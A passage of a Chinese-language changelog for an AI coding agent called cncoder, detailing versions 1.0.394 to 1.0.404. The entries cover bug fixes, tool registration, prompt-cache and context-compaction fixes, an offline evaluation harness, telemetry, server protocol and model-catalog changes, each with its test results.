行哈希、base64→ImageContent、chrono→MCP 缓存、jsonschema/urlencoding/glob/regex 均有真实调用）。
  - **CLI 接线 SubagentManager（落地遗留点 1）**：ReplSession 新增 subagent_manager 字段，provider 可用时经新增的 `create_subagent_manager()`（router 解析 provider → 幂等 `register_subagent_tools()` → `SubagentManager::new`）创建并注入；三个 AgentLoop 创建点全覆盖——启动、`/model` 切换与配置变更后的 rebuild_agent_loop、`/sessions load` 会话恢复（后两者重建引擎后重新注入同一 manager，注册表层共享无需重注册）；`--batch` 批量任务的每个独立 AgentLoop（clone_isolated 共享注册表）同样绑定独立 manager。**server/headless 刻意不接**：二者是手写推理-工具循环（无 AgentLoop 的 manager 拦截层），接线需复制 agent.rs 的并行分派逻辑，风险大于收益，按「不注册即不发布必败 schema」原则保持 12（现 13）个默认工具。
  - **`web_fetch` 恢复为独立工具（落地遗留点 2）**：事实核查发现执行实现 `execute_web_fetch` 一直成熟存活（SSRF 防护：协议白名单 + DNS 预解析固定防 Rebinding + 内网/元数据端点拦截 + 10MB 响应上限流式读取 + 取消支持 + HTML→Markdown + 智能截断），且被 `fetch_url_for_context`（`@url:` 引用展开）复用；但工具未注册，模型调用名经 resolve_tool_name **静默降级为 web_search**——搜索拿不到页面原文，属能力倒退。现正式注册（Network/Medium/可并行/30s 超时，schema：url 必填、format=markdown|text|raw、max_length 默认 50000），dispatch 补臂，删除两处静默改写（executor ALIASES、types.rs，WebFetch/webfetch 别名规范化到 web_fetch），config.toml 补权限项，只读子代理白名单（explore/plan/审查类）加入 web_fetch——搜索类子代理「先搜后抓」链路闭合。
  - **最终工具面**：所有入口默认 13 个（9 核心含 web_search/web_fetch + read_tool_result + 后台三工具）；GUI 13 + 会话 2 + 子代理 1 = 16；CLI 交互/批量 13 + 子代理 1 = 14（CLI 无会话历史工具、无元工具 ask_user 之外差异）；server/headless 13；元工具 task/ask_user/list_available_tools/list_mcp_servers 4 个不进注册表。相关计数/规范名/SSRF 边界/子代理配置测试全部同步。
  - **验证**：cncoder-tools lib 313 + 集成 53 全绿（1 项 Windows 后台进程时序 flaky 复跑通过）；cncoder-core lib 2035、集成 59 全绿；cli/server/evals/sandbox/plugins `--all-targets` check 与 cncoder-gui check 全部通过，零警告。

## [GUI 1.0.404] - 2026-09-28

### Summary of changes

- **Bugfix：修复关闭再打开 APP 后，所有聊天记录的时间都变成"打开时候的时间"的问题**。
  - 根因（双重）：① 历史会话重放 `rebuildDisplayItemsFromEvents` 对缺少 `created_at` 的事件一律用 `new Date()` 兜底，即"重新打开软件的时刻"；② `backfillOriginalTimestamps` **无条件**用持久化 messages 的匹配结果覆盖事件重建时间。会话经过上下文压缩后 messages 只剩"历史摘要 + 最近几轮"，与事件链重建出的完整对话大量错配，顺序兜底把早期消息（事件本身携带真实 `created_at`）的时间整体刷成会话创建时间，显示上（HH:mm）便全部塌缩成打开时刻。
  - 修复：前端重放路径不再用当前时间兜底（user/assistant 缺真实时间时保持 `undefined`），回填函数**只补缺失项、已有事件真实 `created_at` 的项原样保留**（含对象引用，不参与 messages 匹配消耗），messages 也匹配不到时仅回落到跨重开稳定的会话创建时间，绝不写入重开时刻；顺手修正了旧代码 `matchIn(...) ?? nextUnused(...)` 中 `-1 ?? x` 永不触发顺序兜底的隐患。
  - 后端纵深修复：`ChatMessage` 的 6 个构造器（user/system/assistant/assistant_with_tools/tool_result/user_multimodal）创建时写入真实 Unix 秒并随会话持久化，新会话消息时间直接落盘。**缓存安全**：该字段从不进入发往模型的协议 JSON（OpenAI 请求由 `openai_one_message` 手工构造，显式只含 role/content/tool_calls 等协议字段），对 prompt 前缀缓存命中率零影响。
  - **测试**：新增/改写 5 项前端回归（压缩后 messages 错配不得覆盖事件真实时间、缺 `created_at` 旧会话才回填、重放缺时间保持 undefined、created_at 透传与跨重放一致、inference_complete 时间透传），前端 320 项全绿，tsc 零错误。
- **Bugfix：彻底修复 edit_file「缩进无关匹配找到多处」工具错误的死循环**（最新会话 282 次工具调用中该错误连续出现 2 次）。
  - 根因 1：精确匹配多命中分支早已支持 `start_line` ±5 行窗口消歧，但缩进无关（normalize_whitespace）多命中分支**直接报错、完全没实现 `start_line` 消歧**；错误提示却引导模型"使用 start_line 参数"——模型照做后仍报同样错误，是一条死路。现 fuzzy 多命中在提供 `start_line` 时复用窗口逻辑（利用规范化逐行独立、行边界切片与全文件规范化逐字节一致的性质），窗口内唯一命中即映射回原文精确替换；窗口内 0 处或仍多处时给出明确计数；未提供 `start_line` 时错误中直接列出全部匹配所在行号，模型可一次传对行号。
  - 根因 2：错误分类器 `ToolErrorClass::from_error_message` 的 EditConflict 关键词（"多处匹配/处匹配/不唯一"）匹配不到实际文案"缩进无关匹配找到 2 处，请…"（"处"与"匹配"不连续），错误被误判为 Unknown → `recoverable=false`，模型无法走自我纠正路径、前端也按不可恢复错误升级展示。现补齐"缩进无关匹配""处缩进"等关键词，edit_file 与 multi_edit 的同类文案均正确归类为可恢复的 EditConflict。
  - read_file 路径幻觉、edit_file 偶发漏传参数各 1 次失败经分析属模型侧偶发、工具报错行为正常，未改动。
  - **测试**：新增 Rust 回归（fuzzy 两处命中 + start_line 分别精确命中 alpha/beta、窗口 0 处报错含行号、无 start_line 报错列出 `匹配所在行: 2, 14`；4 条实际错误文案全部归类 EditConflict 且 recoverable=true）。
- **重构：清理执行器中「模型不可达」的编辑族死代码**（约 2360 行）。
  - 背景：内置工具只有 `register_builtin_tools` 一个注册入口（注册 13 个），但执行器 `match_tool_and_execute_inner` 里还保留约 60 个从未注册的 `execute_*` 分支；非 MCP/非自定义工具在 `execute()` 主流程强制 registry 查找，未注册工具必然 ToolNotFound，这些分支生产路径永不执行。旧名经 `resolve_tool_name` 统一重写（multi_edit/insert_at_line/replace_lines/hash_edit/apply_patch 等 → edit_file），模型同样无法触达。
  - 本版先清理边界最清晰的**编辑族 5 个工具**：multi_edit、multi_file_edit、insert_at_line、replace_lines、syntax_aware_edit——删除其执行实现（14 个函数，含 prepare/normalize_edits_arg、rename_symbol、add/remove_unused_imports 等专属辅助）、inner dispatch 分支、capture_undo_action 专属撤销 arm 及 36 个专属测试；保留 edit_file 实际依赖的交错存活辅助（normalize_whitespace、map_fuzzy_pos_to_original、collect_match_contexts 等）。
  - 有意保留：`resolve_tool_name` 的旧名→edit_file 重定向（模型发旧名时的兼容兜底，属有用代码）；is_write_operation/extract_affected_files 等跨工具防御性分类表（纯字符串枚举、无执行逻辑，且表内另混有约 50 个其他批次下线工具名，将与 git\_*/run_python/web_fetch/事务/安装类等剩余死分支在后续专项版本统一清理，避免半清理造成不一致）。
  - **验证**：cncoder-tools 测试 777 → 741（恰好减少删除的 36 项），workspace 全量 lib 测试（core 2039 / models 252 / tools 741 / gui 28 等）全绿，零编译错误零新增警告。

## [GUI 1.0.403] - 2026-09-28

### Summary of changes

- **Bugfix：修复任务完成后在聊天记录中上下滚动时，同一用户消息气泡无限重复出现、右侧轮次圆点定位失效的问题**（关闭重开窗口可临时恢复）。
  - 根因：每轮任务完成后，task_summary 文件变更卡片会被「移动到列表末尾」逻辑搬到新位置，但对象保留着**旧下标盖的 `_id`**（如 `m423`）；新一轮的用户消息填入卡片腾空的旧下标后又被盖上同一个 `m423`，导致显示列表中出现两个完全相同的 Virtuoso key。React/Virtuoso 对重复 key 的行在滚动窗口回收复用时协调错乱，表现为视口内同一条消息渲染成无数个副本、行偏移测量缓存损坏（scrollHeight 反复跳动），依赖行索引的圆点导航随之全部失准；重启后因事件一次性重放重建（盖戳发生在最终定序之后）才暂时正常。
  - 修复：`stampStableIds` 增加**列表内 \_id 唯一性保证**——新项与保留旧戳的项撞号时新项顺延 `m<i>#n`；若检测到旧项之间已经撞号（升级前已损坏的内存状态），后出现者同样改号，下一次消息转换即自愈，无需重启。task_summary 卡片本身的既有单卡跟随行为保持不变。
  - **CDP 实测**：在 400+ 项长会话中复现撞键（任务后 user 与 task_summary 同为 `m423`），修复后连续多轮增量追加的全部 key 唯一。
  - **测试**：新增 3 项回归测试（卡片搬家撞键、旧损坏状态自愈、多轮 appendEvents 端到端 key 唯一），前端 317 项测试全绿，tsc 零错误。

## [GUI 1.0.402] - 2026-09-28

### Summary of changes

- **Bugfix：修复「折叠完成任务过程」折叠条点击后无法展开/收起的问题**。
  - 根因：`MessageItem = memo(...)` 的自定义 props 比较器漏比 `processExpanded`。点击折叠条后展开状态（`expandedProcessIds`）确实更新，但因其余 props 引用未变，memo 判定相等跳过重渲染，折叠条永远不响应点击。比较器补齐该字段后展开/收起即时生效；任务进行中最新轮实时平铺、完成后自动折叠、展开态滚动查看与右侧轮次圆点导航均经 CDP 实测验证。
- **优化：输入前缀缓存（prompt prefix caching）命中率精细治理**（参考 Pi 项目，针对 OpenAI 兼容协议自动前缀缓存；实测主用网关 agnes 已能返回 `cached_tokens`，二级请求命中正常）。
  - **修复第 1 层工具结果预算截断的非幂等**：旧实现截断后「切点 + 中文标记」总长度必然再次超过预算，而每轮构建 prompt 都会对全部历史 tool 消息重放压缩——于是同一条已截断消息每轮被再次截断（真实内容逐轮被侵蚀、标记里的字节数逐轮变化），该消息字节每轮都变，其之后全部历史的前缀缓存逐轮击穿。现按「预算 − 标记预留」切分保证结果不超过预算，并识别截断标记对历史消息字节冻结；v1.0.401 及更早产生的旧截断消息同样被识别冻结。
  - **修复第 3 层微压缩的非幂等**：① 软裁剪（2KB-12KB 保留头尾各 1536）产物下一轮仍落在软裁剪区间，标记中「中间 N 字符」随上轮长度变化（实测日志每轮出现「微压缩 2 字符」改写）→ 每轮字节变化击穿缓存；② 硬截断（>12KB）产物约 9KB，下一轮落入软裁剪区间被二次压缩到约 3KB，超出设计意图持续丢失信息。现两类产物均带不动点标记，再次构建原样返回。
  - **todo 任务进度提示移出对话历史**：旧实现把「当前任务进度」system 消息写入历史并在每轮原位改写（todo 状态几乎每轮变化），位于历史中部会击穿其后全部前缀；且该消息在同次构建稍后被「移除尾部 system」逻辑弹出，v1.0.322 起模型实际收不到（事实死代码）。现改为始终清除历史残留、将最新进度放入 Tier3 动态后缀（provider 发送层重定位到当轮最后一条 user），既恢复「模型每轮可见进度」的设计意图，又不落在任何稳定缓存前缀中。
  - **测试**：新增 5 项幂等不动点回归测试（预算截断收敛后 5 轮字节冻结且不超预算、旧版截断消息冻结、软裁剪幂等、硬截断不被二次软裁剪、完整管线跨构建收敛），cncoder-core 2038 项测试全绿，workspace 全量测试通过。

## [GUI 1.0.401] - 2026-09-28

### Summary of changes

- **Feature：设置 → 外观新增「折叠完成任务过程」开关（默认关闭）**。
  - 开启后，每轮任务完成时自动将本轮的工具调用、阶段性 assistant 消息、压缩卡片等执行过程合并为一条「执行过程（N 步）」折叠条（默认收起、可随时展开）；**任务完成总结、task_summary 文件变更卡片、📊 统计行始终独立展示，绝不折叠**；运行中的最新一轮保持实时平铺，历史已完成轮次自动折叠；中断轮次、纯问答轮次不受影响。
  - **结构性防误折**：v1.0.345 曾因旧切分算法在 task_summary 之后存在统计行时把总结卷进折叠区而禁用该功能。重写版以「第一个总结项位置」为切分边界，折叠区只取其之前的切片，并对「末条 assistant 漏打 isTurnFinal 标志（模型截断/流式竞态）」做兜底——只要本轮存在任意完成标志（task_summary / isTurnFinal / `<summary-start>` / `<interrupt-start>`），最后一条 assistant 必然保留在折叠区外。
  - 配置链路：`GeneralConfig.collapse_completed_process`（serde 默认 false，旧配置文件零迁移）→ Tauri `get_config/set_config` → 前端 AppConfig → Layout → ChatPanel；ConfigWatcher 文件热重载即时生效，无需重启。
  - **测试**：`collapseCompletedProcesses` 新增/重写 13 项单测（关闭态同引用、标准折叠、统计行回归、运行中最新轮不折、历史轮折叠+最新轮平铺、多轮全折、标志竞态兜底、仅内容标志、中断轮不折、纯问答不折、无过程项不产生空容器）；前端 314 项测试全绿，tsc 零错误，Rust `cargo check`（core + Tauri）与前端生产构建通过。

## [CLI/GUI 1.0.400] - 2026-09-27

### Summary of changes

- **P2-1：新增 cncoder-evals 离线评估 harness**（workspace 第 9 个 crate：`crates/cncoder-evals`，确定性、零网络）。
  - **case 契约**：`EvalCase { id, description, prompt, fixture_files, turns, expect }`；`ScriptedTurn` 描述逐轮正文/工具调用/脚本化 token，工具参数支持 `${WORKDIR}` 占位符；`Expectations` 支持 Done 终态、错误终态子串（`expect_error_contains`）、工具调用精确序列、失败工具数、文件存在性/包含/全等、迭代上限、token 下限。
  - **ScriptedProvider**：实现 `ModelProvider`（流式主路径 + 非流式回退），逐轮产出 content delta / tool_call delta / 末块 usage+finish_reason；轮次耗尽返回明确 `ModelError`（"脚本轮次耗尽…第 N 轮"），绝不 panic；错误清晰反馈给真实 AgentLoop。
  - **真实装配**：runner 在 tempdir 写入 fixture，以 `ToolRegistry::default()` 内置文件工具（full 权限 + skip_approval）+ ScriptedProvider 驱动**真实 AgentLoop**（受限迭代数），订阅真实 `AgentStreamEvent` 流转录。
  - **转录与重放**：`TranscriptEventKind`（InferenceStart/Token/InferenceComplete/ToolCall/ToolResult/Done/Error）从 AgentStreamEvent 投影；`Transcript` JSONL 写出/读回，指标为纯函数复算（重放一致）。
  - **指标/报告**：成功率、推理步数、输入/输出/总 token、工具错误率、耗时；`EvalReport` JSON + Markdown 渲染；`examples/run_offline` 断言失败退出码 1（CI 门禁语义），`examples/live_smoke` 默认跳过、仅 `CNCODER_EVAL_LIVE=1` + 环境变量配置真实端点时触网。
  - **内置任务集**：`fs-create-then-read`（建文件→读回）与 `fs-tool-failure-recovery`（读不存在文件失败→创建恢复，工具错误率 50%）；实测 3 步/520 token、3 步/450 token。
  - **CI**：ci.yml 增加 `workflow_dispatch` 触发、`evals` 离线门禁 job（随 PR/push 运行）与 `evals-live` 手动 job（仅 workflow_dispatch，读 CNCODER_EVAL\_* secrets）。
  - **测试**：4 项 harness 契约测试（任务集全过且 5 指标齐备、JSONL 重放复算一致、断言失败明确标注不 panic、脚本耗尽明确错误不 panic），全绿；clippy `-D warnings` 零警告、fmt clean。

## [CLI/GUI 1.0.399] - 2026-09-27

### Summary of changes

- **P2-2：遥测契约化（sink 可注入）**（cncoder-core，[telemetry.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/telemetry.rs) 单文件重构；对外便捷函数签名零改动，调用方无需适配）。
  - **版本化对外契约**：`TELEMETRY_SCHEMA_VERSION=1` + `VersionedTelemetryEvent { schema_version, emitted_at(UTC RFC3339), payload }`，payload 沿用 `TelemetryEvent` 的内部 tagged 枚举；文档锁定演进规则——只允许新增变体/可选字段，破坏性变更必须升 schema 版本。
  - **sink trait**：`TelemetrySink: Send + Sync`（`emit(&VersionedTelemetryEvent)` 同步非阻塞 + `buffered_count()` + 异步批量 `flush()`，后两者带默认实现）；内置 `NullSink`（默认/关闭）、`HttpTelemetrySink`（迁移原批量缓冲 + 30s 超时 endpoint POST + 空端点丢弃 + 网络/服务端错误静默丢批，锁中毒不阻塞调用方）、`CallbackSink`（宿主/插件闭包注入）、`VecSink`（内存收集，供测试与 evals 复用）。
  - **客户端装配**：`TelemetryClient::new` 按 enabled 选择 Http/Null（默认行为不变：enabled 默认 false、匿名、静默失败）；新增 `TelemetryClient::with_sink(config, sink)` 与全局 `init_telemetry_with_sink`（与 init 相同的锁内覆盖语义，文档注明仅限启动期）；缓冲与批量/心跳阈值改从 sink 计数读取，统计摘要逻辑不变。
  - **测试**：新增 7 个（信封 JSON 线格式锁定+往返、CallbackSink 收 schema_version=1 事件、enabled=false sink 零事件、VecSink collect/take、HttpSink 无效端点静默失败、空端点丢批、全局自定义 sink 注入）；telemetry 37 项全绿，cncoder-core clippy `-D warnings` 零警告。

## [CLI/GUI 1.0.398] - 2026-09-27

### Summary of changes

- **P1-3：服务端严格协议握手 + 多客户端会话事件路由**（cncoder-server；Tauri GUI 不消费 HTTP API，按契约零改动）。
  - **协议握手 v1（新 `protocol.rs`）**：`POST /api/protocol/hello`（ClientHello `deny_unknown_fields` → ServerHello 返回协议版本区间、服务端版本与 `session-events`/`models-refresh` 特性集），`CURRENT_PROTOCOL_VERSION=MIN_PROTOCOL_VERSION=1`；后续请求以 `X-Protocol-Version` 头协商——无头 legacy 客户端宽松解析正常服务，响应回 `X-Protocol-Version: 1` 与 `X-Protocol-Deprecated: missing-handshake` 仅提示；版本越界（0 或 99）统一 426 `{error:protocol_version_unsupported, supported:{min,current}}`；头值非法 400。
  - **严格请求体（D4）**：`KnownFields` trait + `impl_known_fields!` 宏为 9 个请求 DTO（CreateSession/Chat/UpdateConfig/ExecuteTool/FileTree/WriteFile/EditFile/SwitchModel/RefreshModels）声明顶层字段表，`NegotiatedJson<T>` 提取器仅对 v1 客户端在反序列化前拒绝顶层未知字段（400 `{error:unknown_field, field}`，v1 只保证顶层严格，嵌套严格留待 v2）；legacy 路径与 axum::Json 完全等价。9 个 mutating handler 全部切换，CORS 放行/暴露协商头与 Last-Event-ID。
  - **多客户端会话路由（新 `session_router.rs`）**：`SessionEventRouter` 按会话持有总线——每会话 256 事件环形回放缓冲、每 attachment 128 容量 mpsc；`GET /api/sessions/{id}/events?attachment_id=` 建立 SSE attachment（建立前校验会话存在，不存在 404），事件信封 `{seq, attachment_id, type, ...原扁平字段}`，`Last-Event-ID` 断线增量补发、seq 过旧先发 `event_replay_unavailable` 再推实时；慢消费者通道满即单独摘除并计数，不影响其他客户端；RAII 守卫在 SSE 断开时自动 detach，`DELETE .../attachments/{id}` 主动幂等摘除，删除会话整体回收总线。
  - **/chat 单触点双发**：推理任务仍只写原内部通道，新增转发器固定「先发起连接（行为/断线收敛不变）→ 再 publish 总线」顺序，发起连接不入注册表故无重复事件。
  - **测试**：新增 18 个（6 路由层：双客户端有序同 seq fan-out、增量回放、过旧缺口、慢消费者隔离、detach 幂等/删会话、自定义 ID；2 信封渲染；10 项 axum 应用测试：hello 200/426×2/未知字段、legacy 宽松+提示头、v1 未知字段 400 带字段名、v1 合法通过、请求头越界 426、attach 404、detach 幂等）；cncoder-server 31 项全绿，全 workspace clippy `-D warnings` 零警告、测试全绿。

## [CLI/GUI 1.0.397] - 2026-09-27

### Summary of changes

- **P1-2：会话持久化品牌类型 ID + rewind 回放契约**（cncoder-core，跨 cncoder-server / cncoder-cli / cncoder-gui 构造点适配）。
  - **品牌类型 ID（编译期防混用，线格式零变化）**：`SessionId(String)` 字段收窄为私有并补齐 `as_str`/`From<String>`/`From<&str>`/`From<SessionId> for String`/`AsRef<str>`/`Borrow<str>`/`FromStr` 转换面，`#[serde(transparent)]` 保证旧 JSON 中的裸字符串 ID 直接可读、写出仍是裸字符串；新增 `SnapshotId(Uuid)` 品牌类型（transparent，含 `as_uuid`/双向 `From<Uuid>`/`FromStr`/Copy），`SessionSnapshot.id` 由裸 `Uuid` 改型，旧快照文件中的 Uuid 字符串可无缝反序列化。server/CLI/GUI 边界的裸 String 接口未改，protocol.rs 同名类型别名保持孤岛不动。
  - **rewind undo 快照持久化 + 回放一致性校验**：`MessageRewindSnapshot` 增加 Serialize/Deserialize 与 `is_consistent()`（可见计数不越消息总数且等于真实可见计数，system/tool 消息不计入）；`SessionData` 新增 `#[serde(default, skip_serializing_if = "Option::is_none")] rewind_undo_snapshot`（缺省即 None，旧文件天然兼容），`to_data()` 带出快照、`from_data()` 仅在一致性校验通过时恢复，损坏/篡改快照静默丢弃不阻断会话加载；GUI 三处增量保存路径改为透传既有快照，避免保存时清空 undo 状态。
  - **回放契约测试（9 个新增）**：SessionId 线格式/转换面/Borrow 查找、SnapshotId 与裸 Uuid JSON 等价及旧格式反序列化、rewind→to_data→from_data→undo 全链路消息计数与内容一致、不一致快照恢复时丢弃、移除全部后加字段的旧版 SessionData JSON 直接可读（向后兼容硬约束）、分支父子链接/标题/消息持久化往返、快照 JSON serde 与 is_consistent 边界、快照经 SessionStore 真实落盘 load 恢复。cncoder-core 2026 项测试全绿，全 workspace clippy `-D warnings` 零警告。

## [CLI/GUI 1.0.396] - 2026-09-27

### Summary of changes

- **P1-1 收尾：动态模型目录 TTL 缓存 + 强制刷新端点 + GUI 刷新入口**（cncoder-models / cncoder-server / cncoder-gui）。
  - **router 动态目录（cncoder-models/router.rs）**：`ModelRouter` 新增共享 `catalog_cache: Arc<Mutex<HashMap<String, CachedCatalog>>>`（TTL 300s，常量 `MODEL_CATALOG_TTL_SECS`），`list_models_cached(provider, force_refresh)` 命中 TTL 直接返回、未命中调 `ModelProvider::list_models()` 动态拉取并与静态配置求并集（动态在前、去重补尾，D1 决策）；`UnsupportedFeature` 与网络错误均静默回退静态列表且不写缓存（下次自动重试）；`refresh_catalog(provider, force)` 用 `futures::join_all` 并发刷新全部/指定 provider，刷新在 router 廉价 Clone 的快照上执行、克隆体经 Arc 共享缓存，不持锁跨 await。新增 `is_model_known`/`is_model_known_for`（静态 ∪ 缓存的模型存在性判定，纯缓存不触网）。7 个新单测覆盖 TTL 命中不重复拉取、force 绕 TTL、失败回退+重试、不支持 provider 走静态、并集去重动态在前、Clone 共享缓存、全量/单 provider 刷新；既有 2 个 Faux handoff 测试不回归。
  - **server 端点（cncoder-server）**：新增 `POST /api/models/refresh`（请求体 `{provider?: string, force?: bool}`，返回与 GET /api/models 同构目录；未注册 provider 返回 400 INVALID_PROVIDER）；`switch_model` 与 `validate_model_exists` 的模型存在性口径从「仅静态 available_models」改为 `is_model_known`（含 default_model 与动态缓存），刷新发现的新模型无需重启/改配置即可切换。3 个 axum 应用测试覆盖空 router 刷新 200、未注册 provider 400、校验口径变化。
  - **GUI 入口（cncoder-gui）**：新增 Tauri 命令 `refresh_model_catalog(provider, force)`（过滤 `__cncoder_auto__`、按名排序、快照执行不阻塞 router）；聊天面板模型下拉旁新增刷新按钮（spinner/禁用态/i18n 中英双语，成功提示模型总数、失败 Toast 报错），下拉状态经纯函数 `mergeRefreshedCatalog`（utils/modelCatalog.ts）做不可变合并：刷新结果整体覆盖同名 provider 分组、缺失分组容错保留、跨 provider 去重、自动选择标记过滤、空结果不清空，附 4 个 vitest。
  - **工程质量**：cncoder-models 与 cncoder-server 测试全绿、clippy `-D warnings` 零警告（顺带清理 failover Faux 测试模块 2 个历史警告），GUI `tsc --noEmit` 通过、vitest 306 项全绿。

## [CLI/GUI 1.0.395] - 2026-09-27

### Summary of changes

- **P0-1：Hook 拒绝路径回归测试补全（cncoder-plugins / cncoder-core）**：修复 `test_p01_prepare_request_denying_gate` 对 Prompt 型 Gate 钩子无交互输入时行为的错误假设——实际插件侧既有协议中，Command 型钩子输出 `deny`（hooks.rs:897-904 约定的真实拒绝协议）才是拦截路径，Prompt 型在无 LLM provider 时可交互输入缺失时返回 None（放行）而非拦截。测试改用 Command 型 `echo deny` 真实验证 `execute_hooks` 拦截分支，agent.rs 5 个 P0-1 单测全部通过，杜绝「Prompt 钩子未配置 provider 时被误判为必须拦截」类回归。
- **P1-1：动态模型目录 + 跨 Provider handoff 能力透传（cncoder-models）**：`ModelProvider` trait 新增可选方法 `list_models`（默认返回静态 `available_models`，保持既有 provider 零改动兼容）；Ollama 动态探测、OpenAI/Gemini/Anthropic 等主流 provider 覆盖为真实目录查询（Gemini `models:list`、OpenAI `/v1/models` 等），6 家委托型 provider 统一桥接。新增 `FauxProvider` 测试双生体与 2 个 handoff 能力透传单测（failover.rs）：验证配额失败（429）触发 provider 切换后，工具/图像/流式能力由目标 provider config 独立提供不丢失、目标动态模型目录可独立刷新、能力降级如实反映不被 handoff 逻辑掩盖。
- **工程质量**：`cargo test --workspace` 全绿（cncoder-models 245 项含 2 个新 handoff 测试、cncoder-tools 775 项等全套件零失败），`cargo check --workspace` 通过。

## [CLI/GUI 1.0.394] - 2026-09-27

### Summary of changes

- **彻底修复 read_file/edit_file 被 Doom Loop 反复误拒事故：长会话中 11 次「工具权限不足：检测到 Doom Loop」拒绝经取证 100% 为误判**（会话取证 `session_202609270933051820000.json`：9 次 read_file、2 次 edit_file 被拦，参数各不相同——如读同一文件 `offset:8300,limit:200` 与 `offset:10281,limit:100` 两个不同区段被判「相同参数重复 3 次」，同轮并行发出的两个区段读取还会互相计数；对同一文件 old_str/new_str 完全不同的连续编辑同样被拦）。
  - **根因（Executor/Agent 双层同一缺陷）**：判重身份键只保留归一化路径，丢弃全部区分参数。Executor 层 `normalize_tool_identity` 键为 `tool:<路径>`，Agent 层两处手工签名只拼 `file_path`，read_file 的 offset/limit、edit_file 的 old_str/new_str/intent、write_file 的 content 全部丢失。
  - **身份键重写**：统一为 `<工具>:<归一化目标>[:<16位区分参数指纹>]`——路径仍做正反斜杠/相对绝对/盘符大小写/`.`..` 冗余段归一（防书写变体绕过），其余参数剔除目标字段与 null 后按键名排序哈希（JSON 键序无关），无区分参数时省略指纹段保持旧形态；command 只折叠空白不做路径归一（`cargo test foo`与`cargo test bar\` 必须区分）。Agent 层并发批/串行执行/连续失败计数三处全部改用同一身份函数，两层检测口径一致。
  - **只读 churn 检测防绕过**：`find_readonly_churn` 原先按首个冒号切出目标，指纹段与 Windows 盘符冒号会让「同文件反复翻页读」拆成多个目标、检测永不命中；新增右端 16 位 hex 指纹剥离，按「工具+归一化目标」聚合，盘符冒号原样保留；注入给模型的收敛提示只展示可读路径。
  - **修 Doom Loop 批准后二次被拒**：执行期 Doom Loop 拦截此前走通用权限弹窗通道，批准后既不清 Executor 判重历史也不加运行时豁免，工具重跑必被再次拒绝。现识别 Doom Loop 拒绝（剥掉误导性的「工具权限不足：」前缀——这不是文件系统权限问题）并转入专用审批分支：批准即清历史 + runtime_overrides 放行 + 临时批准随轮次清理；同批混有沙箱真实拒绝时自动降级为通用审批，防止借豁免绕过安全检查。
  - **修 edit_file 错误提示 `{path}` 占位符未替换**：old_str 匹配失败的引导文案用 `push_str` 写死 `read_file(file_path="{path}")`，模型会照抄字面量去读不存在的文件，失败后再读、直接形成恶性循环；两处分支均改为填入真实路径。
  - **工程质量**：新增回归测试覆盖翻页读/并行区段读/连续不同编辑全部放行、完全同参第 3 次仍拦截、路径变体收敛、空白命令折叠、churn 指纹聚合与盘符冒号；cncoder-tools 775 项、cncoder-core 2013 项测试全绿，clippy 零警告。
- **修复 GUI 聊天面板流式输出时当前消息圆点冻结、钉底乱跳问题**：圆点定位从 Virtuoso `rangeChanged` 回调（流式期 increaseViewportBy 放大到 100k px 后该回调不触发，圆点停在旧消息）改为 scroller 原生 scroll 事件 + 视口中心 DOM 命中（行容器打 `data-item-index`/`data-user-dot`，rAF 节流）；钉底定时器与 followOutput 增加 300ms 惯性静止门控，流式输出中途不再反复抢夺滚动位置；`rangeChanged` 精简为仅处理历史加载占位。前端 `tsc --noEmit` 与 302 项 vitest 全过。
- **流式网络重试加固（cncoder-models）**：新增 `retry_delay_capped`（指数退避尊重服务端 Retry-After 提示，但统一封顶 60s，避免网关给超长 hint 时长时间僵死）与 `should_retry_header`（解析服务端自定义「是否可重试」响应头，明确不可重试的错误立即失败不再空耗重试次数），附 7 个边界单测。
- **修复上下文压缩死循环事故：46 分钟内连压 22 次，prompt 从 109K 一路涨到 240K，路由超时、会话烂尾被用户手工中断**（会话事件取证 `session_202609262156595210000.json`：任务为对比 cncoder 与 Pi 出改进计划，242 个事件中 22 次 CompactionPerformed、31 条压缩 Warning；第 1 次压缩 39→7 条消息后 prompt 不降反升至 158K，其后每轮必压 169K→182K→200K→224K→231K→240K，期间大量 8→8、10→10 零删减压缩，摘要滚到 9K-15K 字符，模型还自写 `<summary-start>` 进度块被摘要器逐字复述）。取证定位七类根因并逐一修复：
  - **根因 1（压缩后水位必落再触发线）**：尾部保留预算锚定窗口容量 16%（clamp 8K-30K），100K 阈值/200K 窗口下单尾部就放 30K token；摘要 max_tokens 按 `0.8×20%×窗口`放行到 32K；每次压缩还注入一条含**完整摘要+任务目标+进度摘要**的 forced_continue user 消息（摘要全文双份驻留）。压缩后水位直接落在第 4 层 80% 再压缩线上，结构上必然每轮一压。现：尾部预算改锚 compaction_threshold 的 15%（clamp 4K-12K）；摘要硬上限 6000 token + 6000 字符双封顶（换行边界截断）；续行消息不再复制摘要全文，只留指针，任务目标截 1000 字、待办速览截 800 字。
  - **根因 2（防空转闸门失效）**：`compaction_no_reduction` 每轮在 BuildingPrompt 末尾被无条件复位，有新消息即重新 arm，零删减压缩照跑。新增**压缩冷却闸门**（距上次压缩新增内容不足阈值 20% 不再发起 LLM 压缩）与**无效熔断**（压缩后水位仍 ≥70% 阈值则本任务永久关闭 LLM 压缩），两个闸门在新任务入口随 `clear_compaction_state` 一起重置。
  - **根因 3（摘要无硬上限/脏输入）**：弱模型无视 max_tokens，且模型自产 `<summary-start>` 块、单条巨型工具输出都被原样喂给摘要器。现摘要落库前强制字符封顶；送入摘要器前剥离自产摘要块（兼容无闭合标签残留），单条消息统一 4000 字符头 3/4 尾 1/4 截断；摘要提示词增加 OUTPUT BUDGET 硬约束（≤4000 汉字、禁止粘贴代码/日志/工具输出）。
  - **根因 4（关键状态消息无界豁免）**：含"任务列表已更新"或 `[x]`/`[ ]`/`[~]`/`[PLAN]`/`[TASK_TREE]` 标记的消息完全跳过截断，子代理报告可单条数十 K token 无限驻留。改为**有界豁免**（上限 12000 字符，约为常规消息 6 倍，既保结构又封顶）。
  - **根因 5（MCP 幽灵工具）**：Tavily 服务器注册后死亡，registry/self.tools 的清理逻辑生效，但 `locked_tools` 快照整场不重建，模型持续看到 4 个必失败的 `mcp__Tavily_Search__*` 工具反复调用。现 `tool_definitions()` 每次返回前按 MCP 客户端实时健康状态（healthy && alive）过滤快照中的外部 `mcp__` 工具（内置 `mcp__builtin__*` 豁免），锁定前也先过滤。
